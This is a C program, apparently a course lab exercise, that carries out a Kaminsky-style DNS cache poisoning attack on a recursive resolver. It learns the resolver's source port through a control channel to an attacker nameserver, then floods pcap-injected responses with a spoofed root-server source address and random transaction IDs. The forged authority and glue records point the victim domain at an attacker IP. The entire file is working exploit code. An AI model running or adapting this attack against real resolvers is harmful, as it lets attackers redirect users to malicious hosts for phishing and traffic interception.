#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <time.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/ether.h>

#include <ldns/ldns.h>
#include <pcap.h>

#define RESOLVER_IP         "192.168.1.203"
#define RESOLVER_PORT       53

#define ROOT_NS_IP          "192.168.1.204"   //spoofed source IP
#define ATTACKER_NS_IP      "192.168.1.201"   // attackerAuthNS
#define CTRL_PORT           5555

#define ATTACKER_CLIENT_MAC "02:42:ac:11:00:02"
#define RESOLVER_MAC        "02:42:ac:11:00:03"

#define VICTIM_SUFFIX       "example1.cybercourse.example.com"
#define VICTIM_FQDN         "www." VICTIM_SUFFIX
#define POISON_IP           "6.6.6.6"

#define NUM_ROUNDS              12u
#define TXID_GUESSES_PER_ROUND  50000u


static void mac_from_text(const char *txt, uint8_t mac[6]) {
    if (sscanf(txt, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &mac[0], &mac[1], &mac[2],
               &mac[3], &mac[4], &mac[5]) != 6) {
        exit(1);
    }
}

static uint16_t calculate_ip_checksum(const void *buffer, size_t length) {
    const uint16_t *word_ptr = (const uint16_t *)buffer;
    uint32_t accumulator = 0;
    size_t i = 0;
    for (; i < length / 2; i++) {
        accumulator += word_ptr[i];
    }
    if (length % 2) {
        const uint8_t *byte_ptr = (const uint8_t *)buffer;
        accumulator += byte_ptr[length - 1];
    }
    accumulator = (accumulator & 0xFFFF) + (accumulator >> 16);
    accumulator = (accumulator & 0xFFFF) + (accumulator >> 16);

    return (uint16_t)(~accumulator);
}

// TCP control connection to attackerAuthNS
static int open_ctrl_channel(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) {
        exit(1);
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port   = htons(CTRL_PORT);
    if (inet_pton(AF_INET, ATTACKER_NS_IP, &addr.sin_addr) != 1) {
        close(s);
        exit(1);
    }

    if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(s);
        exit(1);
    }

    return s;
}

// plain UDP socket for normal queries
static int open_udp_sender(void) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        exit(1);
    }
    return s;
}

//one-shot LDNS query to the resolver (used for the initial attacker name)
static void send_attacker_query(int udp_sock) {
    const char *name_str = "www.attacker.cybercourse.example.com";

    ldns_rdf *name = ldns_dname_new_frm_str(name_str);
    if (!name) {
        exit(1);
    }

    ldns_pkt *pkt = ldns_pkt_query_new(
        name,
        LDNS_RR_TYPE_A,
        LDNS_RR_CLASS_IN,
        LDNS_RD
    );
    if (!pkt) {
        ldns_rdf_deep_free(name);
        exit(1);
    }

    uint8_t *wire = NULL;
    size_t wire_len = 0;
    ldns_status st = ldns_pkt2wire(&wire, pkt, &wire_len);
    if (st != LDNS_STATUS_OK) {
        ldns_pkt_free(pkt);
        exit(1);
    }

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(RESOLVER_PORT);
    if (inet_pton(AF_INET, RESOLVER_IP, &dst.sin_addr) != 1) {
        free(wire);
        ldns_pkt_free(pkt);
        exit(1);
    }

    ssize_t sent = sendto(udp_sock,
                          wire,
                          wire_len,
                          0,
                          (struct sockaddr *)&dst,
                          sizeof(dst));
    if (sent < 0 || (size_t)sent != wire_len) {
        free(wire);
        ldns_pkt_free(pkt);
        exit(1);
    }

    free(wire);
    ldns_pkt_free(pkt);
}

// read port from control channel
static uint16_t get_resolver_port(int ctrl_sock) {
    char buf[32];
    size_t pos = 0;

    while (pos + 1U < sizeof(buf)) {
        char c;
        ssize_t n = recv(ctrl_sock, &c, 1, 0);
        if (n < 0) {
            exit(1);
        }
        if (n == 0) {
            exit(1);
        }
        if (c == '\n') {
            break;
        }
        buf[pos++] = c;
    }
    buf[pos] = '\0';

    long port = strtol(buf, NULL, 10);
    if (port <= 0L || port > 65535L) {
        exit(1);
    }
    return (uint16_t)port;
}

// make Kaminsky-style dns packet for a given subdomain
static ldns_pkt *make_kaminsky_pkt(const char *subdomain,
                                   const char *poison_ip) {

    ldns_pkt *p = ldns_pkt_new();
    if (!p) return NULL;

    char buf[512];
    ldns_status st;
    ldns_rr *rr = NULL;
    ldns_rdf *qname = ldns_dname_new_frm_str(subdomain);
    if (!qname) {
        ldns_pkt_free(p);
        return NULL;
    }

    //ques
    ldns_rr *q_rr = ldns_rr_new();
    if (!q_rr) {
        ldns_rdf_deep_free(qname);
        ldns_pkt_free(p);
        return NULL;
    }
    ldns_rr_set_owner(q_rr, qname);
    ldns_rr_set_type(q_rr, LDNS_RR_TYPE_A);
    ldns_rr_set_class(q_rr, LDNS_RR_CLASS_IN);
    ldns_pkt_push_rr(p, LDNS_SECTION_QUESTION, q_rr);

    //ans
    (void)snprintf(buf, sizeof(buf), "%s. 60 IN A 1.2.3.4", subdomain);
    st = ldns_rr_new_frm_str(&rr, buf, 0, NULL, NULL);
    if (st == LDNS_STATUS_OK && rr != NULL) {
        ldns_pkt_push_rr(p, LDNS_SECTION_ANSWER, rr);
    } else if (rr != NULL) {
        ldns_rr_free(rr);
    }

    //ns
    (void)snprintf(buf, sizeof(buf),
                   "%s. 60 IN NS www.%s.",
                   VICTIM_SUFFIX,
                   VICTIM_SUFFIX);
    rr = NULL;
    st = ldns_rr_new_frm_str(&rr, buf, 0, NULL, NULL);
    if (st == LDNS_STATUS_OK && rr != NULL) {
        ldns_pkt_push_rr(p, LDNS_SECTION_AUTHORITY, rr);
    } else if (rr != NULL) {
        ldns_rr_free(rr);
    }

    //glue
    (void)snprintf(buf, sizeof(buf),
                   "www.%s. 60 IN A %s",
                   VICTIM_SUFFIX,
                   poison_ip);
    rr = NULL;
    st = ldns_rr_new_frm_str(&rr, buf, 0, NULL, NULL);
    if (st == LDNS_STATUS_OK && rr != NULL) {
        ldns_pkt_push_rr(p, LDNS_SECTION_ADDITIONAL, rr);
    } else if (rr != NULL) {
        ldns_rr_free(rr);
    }

    ldns_pkt_set_qr(p, 1);
    ldns_pkt_set_aa(p, 1);
    ldns_pkt_set_rd(p, 0);
    ldns_pkt_set_ra(p, 0);

    return p;
}

// wrap DNS payload in ethernet+ip+udp and push with pcap
static void inject_spoof(pcap_t *handle,
                         uint16_t resolver_port,
                         const uint8_t *dns_payload,
                         size_t dns_len) {
    uint8_t frame[2000];
    size_t offset = 0;

    struct ether_header *eth = (struct ether_header *)frame;
    mac_from_text(RESOLVER_MAC, eth->ether_dhost);
    mac_from_text(ATTACKER_CLIENT_MAC, eth->ether_shost);
    eth->ether_type = htons(ETHERTYPE_IP);
    offset += sizeof(struct ether_header);

    struct ip *iph = (struct ip *)(frame + offset);
    memset(iph, 0, sizeof(struct ip));
    iph->ip_v   = 4;
    iph->ip_hl  = 5;
    iph->ip_tos = 0;
    iph->ip_len = htons((uint16_t)(sizeof(struct ip) +
                                   sizeof(struct udphdr) +
                                   dns_len));
    iph->ip_id  = htons(0x4321);
    iph->ip_ttl = 64;
    iph->ip_p   = IPPROTO_UDP;
    if (inet_pton(AF_INET, ROOT_NS_IP, &iph->ip_src) != 1) return;
    if (inet_pton(AF_INET, RESOLVER_IP, &iph->ip_dst) != 1) return;
    iph->ip_sum = 0;
    iph->ip_sum = calculate_ip_checksum(iph, sizeof(struct ip));
    offset += sizeof(struct ip);

    struct udphdr *udp = (struct udphdr *)(frame + offset);
#ifdef __FAVOR_BSD
    udp->uh_sport = htons(53);
    udp->uh_dport = htons(resolver_port);
    udp->uh_ulen  = htons((uint16_t)(sizeof(struct udphdr) + dns_len));
    udp->uh_sum   = 0;
#else
    udp->source = htons(53);
    udp->dest   = htons(resolver_port);
    udp->len    = htons((uint16_t)(sizeof(struct udphdr) + dns_len));
    udp->check  = 0;
#endif
    offset += sizeof(struct udphdr);

    memcpy(frame + offset, dns_payload, dns_len);
    offset += dns_len;

    // udp checksum
    struct {
        uint32_t src;
        uint32_t dst;
        uint8_t  zero;
        uint8_t  proto;
        uint16_t udp_len;
    } __attribute__((packed)) pseudo;

    pseudo.src   = iph->ip_src.s_addr;
    pseudo.dst   = iph->ip_dst.s_addr;
    pseudo.zero  = 0;
    pseudo.proto = IPPROTO_UDP;
#ifdef __FAVOR_BSD
    pseudo.udp_len = udp->uh_ulen;
    size_t udp_len = (size_t)ntohs(udp->uh_ulen);
#else
    pseudo.udp_len = udp->len;
    size_t udp_len = (size_t)ntohs(udp->len);
#endif

    size_t pseudo_len = sizeof(pseudo) + udp_len;
    uint8_t *tmp = (uint8_t *)malloc(pseudo_len);
    if (!tmp) {
        return;
    }

    memcpy(tmp, &pseudo, sizeof(pseudo));
    memcpy(tmp + sizeof(pseudo),
           (frame + sizeof(struct ether_header) + sizeof(struct ip)),
           udp_len);

    uint16_t udp_csum = calculate_ip_checksum(tmp, pseudo_len);
    free(tmp);

#ifdef __FAVOR_BSD
    udp->uh_sum = udp_csum;
#else
    udp->check = udp_csum;
#endif

    (void)pcap_inject(handle, frame, offset);
}

// send a recursive query for a subdomain
static void send_victim_query(int udp_sock, const char *name_str) {
    ldns_rdf *name = ldns_dname_new_frm_str(name_str);
    if (!name) {
        exit(1);
    }

    ldns_pkt *pkt = ldns_pkt_query_new(
        name,
        LDNS_RR_TYPE_A,
        LDNS_RR_CLASS_IN,
        LDNS_RD
    );
    if (!pkt) {
        ldns_rdf_deep_free(name);
        exit(1);
    }

    uint8_t *wire = NULL;
    size_t wire_len = 0;
    ldns_status st = ldns_pkt2wire(&wire, pkt, &wire_len);
    if (st != LDNS_STATUS_OK) {
        ldns_pkt_free(pkt);
        exit(1);
    }

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(RESOLVER_PORT);
    if (inet_pton(AF_INET, RESOLVER_IP, &dst.sin_addr) != 1) {
        free(wire);
        ldns_pkt_free(pkt);
        exit(1);
    }

    ssize_t sent = sendto(udp_sock,
                          wire,
                          wire_len,
                          0,
                          (struct sockaddr *)&dst,
                          sizeof(dst));
    if (sent < 0 || (size_t)sent != wire_len) {
        free(wire);
        ldns_pkt_free(pkt);
        exit(1);
    }

    free(wire);
    ldns_pkt_free(pkt);
}

// build something like ww<round>.example1.cybercourse.example.com
static void make_round_name(char *out, size_t out_len, unsigned int round) {
    int n = snprintf(out, out_len, "ww%u.%s", round, VICTIM_SUFFIX);
    if (n < 0 || (size_t)n >= out_len) {
        exit(1);
    }
}

// one Kaminsky round
static void run_round(int udp_sock,
                      uint16_t resolver_port,
                      unsigned int round,
                      pcap_t *handle) {
    char sub[256];
    make_round_name(sub, sizeof(sub), round);

    send_victim_query(udp_sock, sub);

    ldns_pkt *templ = make_kaminsky_pkt(sub, POISON_IP);
    if (!templ) {
        return;
    }

    uint8_t *wire = NULL;
    size_t wire_len = 0;
    ldns_status st = ldns_pkt2wire(&wire, templ, &wire_len);
    if (st != LDNS_STATUS_OK || wire == NULL || wire_len == 0U) {
        ldns_pkt_free(templ);
        return;
    }

    for (unsigned int i = 0; i < TXID_GUESSES_PER_ROUND; ++i) {
        uint16_t txid = (uint16_t)((unsigned int)rand() % 65536u);
        wire[0] = (uint8_t)(txid >> 8);
        wire[1] = (uint8_t)(txid & 0xFFu);
        inject_spoof(handle, resolver_port, wire, wire_len);
    }

    free(wire);
    ldns_pkt_free(templ);
}

int main(void) {
    srand((unsigned int)time(NULL));

    int ctrl_sock = open_ctrl_channel();
    int udp_sock  = open_udp_sender();

    send_attacker_query(udp_sock);

    uint16_t resolver_port = get_resolver_port(ctrl_sock);

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t *handle = pcap_open_live("eth0", BUFSIZ, 0, 1000, errbuf);
    if (!handle) {
        close(udp_sock);
        close(ctrl_sock);
        return 1;
    }

    for (unsigned int r = 0; r < NUM_ROUNDS; ++r) {
        run_round(udp_sock, resolver_port, r, handle);
    }

    pcap_close(handle);
    close(udp_sock);
    close(ctrl_sock);
    return 0;
}

